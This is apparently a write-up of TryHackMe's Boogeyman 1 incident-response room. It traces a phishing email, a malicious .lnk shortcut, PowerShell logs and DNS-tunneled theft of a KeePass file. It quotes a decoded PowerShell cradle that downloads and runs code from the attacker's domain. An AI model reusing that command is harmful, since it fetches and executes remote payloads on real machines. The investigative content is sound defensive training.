# Boogeyman 1 Room

<img src="images/boogeyman.png" width="40%" alt="logo">

This is a writeup for the Boogeyman 1 room which can be found on TryHackMe.

If you want to try this room for yourself here is the link: https://tryhackme.com/room/boogeyman1

This room is about analysing Tactics, Techniques, and Procedures executed by a threat group, starting from initial access to achieving their objectives.

The premise follows a person/group referred to as the **Boogeyman** and has sent a phishing email to Julianne containing a malicious document. She tried opening the document and her workstation has become compromised. So lets investigate!

## Email Analysis

Let's check out the email that caused the attack. For this I'll be using Thunderbird to view the email.

<img src="images/email.png" alt="email">

We can see the email is from **agriffin@bpakcaging.xyz** and sent to **julianne.westcott@hotmail.com**. We can also see that a file was attached named **Invoice.zip** which according to the email needs to be decrypted with the password **Invoice2023!**. This is most likely to obfuscate the real payload the attacker is sending so that it can bypass any security filters.

<img src="images/attachment.png" alt="file in email attachment">

If we delve deeper into the source contents of the email we can find more information on the sender.

<img src="images/DKIM-Signature.png" alt="DKIM signature">

I did a search for **DKIM**. Domain Keys Identified Mail Signing is used for proving an email is authorized by the domain owner, meaning its contents weren't altered during transit. In this case we can see that the signature for the unsubscribe button is from **elasticmail**.

Going back to the file that was sent, I decrypted it and was left with **Invoice_20230103.lnk**

<img src="images/file.png" alt="file">

**.lnk** files are commonly used to point to apps or files without having to duplicate files, it's essentially a shortcut tool. However, it can also be used for malicious means.

I used the **lnkparse** tool to find out more on what the file sent is trying to do.

<img src="images/lnk_command.png" alt="command for lnk">

Looking through the contents of the file I found this:

<img src="images/lnk_file.png" alt="lnk parse command">

We can see the file is using **powershell.exe** and is executing an encoded command. The command uses **-nop** which is short for **-NoProfile** which tells powershell to run the following command without loading other scripts to prevent conflict with other files. **-windowstyle hidden** is used to prevent a window openning up when the command runs. And then **-enc** is used to decode the following text. 

In legitimate use cases, encoding/decoding powershell commands is used to make scripts easier to write by preventing confusion with quotation marks or other special characters. In this case its being used to obfuscate the command so that it can pass through any **EDR**'s.

<img src="images/decoded_command.png" alt="decoded command">

After decoding in cyber chef we get:

>iex (new-object net.webclient).downloadstring('`http://files.bpakcaging.xyz/update`')

**iex** is shorthand for **Invoke-Expression** which is used for running code. We can also see in the command that its downloading contents from `http://files.bpakcaging.xyz/update`

## Endpoint Security

We know that the attack is using powershell, so we will look at powershell logs and see what's going on.

I'll be using **jq** to analyse the powershell logs.

<img src="images/jq_result.png" alt="result from jq">

Looking at what the logs say, we see that the **bpakcaging** domain has 2 different subdomains, **cdn** and **files**. We can also see that the attacker tries to download a powershell script from GitHub called **Invoke-Seatbelt.ps1**. Looking into what this file does, it turns out it's a tool which collects telemetry data.

We also see that the attacker tries to access **plum.sqlite** using **sq3.exe**. **plum.sqlite** is a file which stores users sticky notes locally on a device. On this device we can see the user is using **Microsoft Sticky Notes**. **sq3.exe** is likely a shorthand name for **sqlite3.exe** which is a tool that can be used to look at **SQL** files through a shell

The attacker has also managed to exfiltrate a file called **protected_data.kdbx** using **nslookup**. **.kdbx** is a file extension which is utilised by **KeePass**. If we look deeper into how the attacker exfiltrated the file, we can see they split the file into pieces and converted the strings into **hex**.

Lastly, we can also see that the data is being sent to **167.71.211.113**.

## Network Traffic Analysis

Now that we know what the attacker has done, we need to understand what the network looked like while this exfiltration was happening.

Firstly, I tried searching for **bpakcaging** and I found this within the tcp stream. We can see that the attackers server is using **Python**.

<img src="images/bpakcaging_search.png" alt="bpakcaging search">

Earlier in the investigation we learnt that data was being exfiltrated using **nslookup** and being sent to **167.71.211.113**. I did a search, and we can clearly see by the results that the data is being exfiltrated using the **DNS Tunneling** technique.

<img src="images/dns_tunneling.png" alt="dns_tunneling">

So now that we know exactly what's going on, it's time to see what was exfiltrated.

I tried manually searching some of the packets and I found this:

<img src="images/password.png" alt="password">

We can see a master password header, followed by the string that I highlighted, which is likely the password for the **KeePass** file

For the next part I'll be using **tshark** because we need to fetch the hex values for several of the dns packets.

<img src="images/tshark_output.png" alt="tshark output">

I saved this value and cleaned up the junk string text in cyberchef. I try to save the output as a file:

<img src="images/cyber_chef_file_key.png" alt="key">

I don't have KeePass already installed, so I installed it quickly which you can find [here](https://keepass.info).

I opened the file using KeePass and put in the password:

<img src="images/key_password.png" alt="password for keepass">

Opening the file reveals this:

<img src="images/keepass_contents.png" alt="keepass contents">

And that's the end of the room!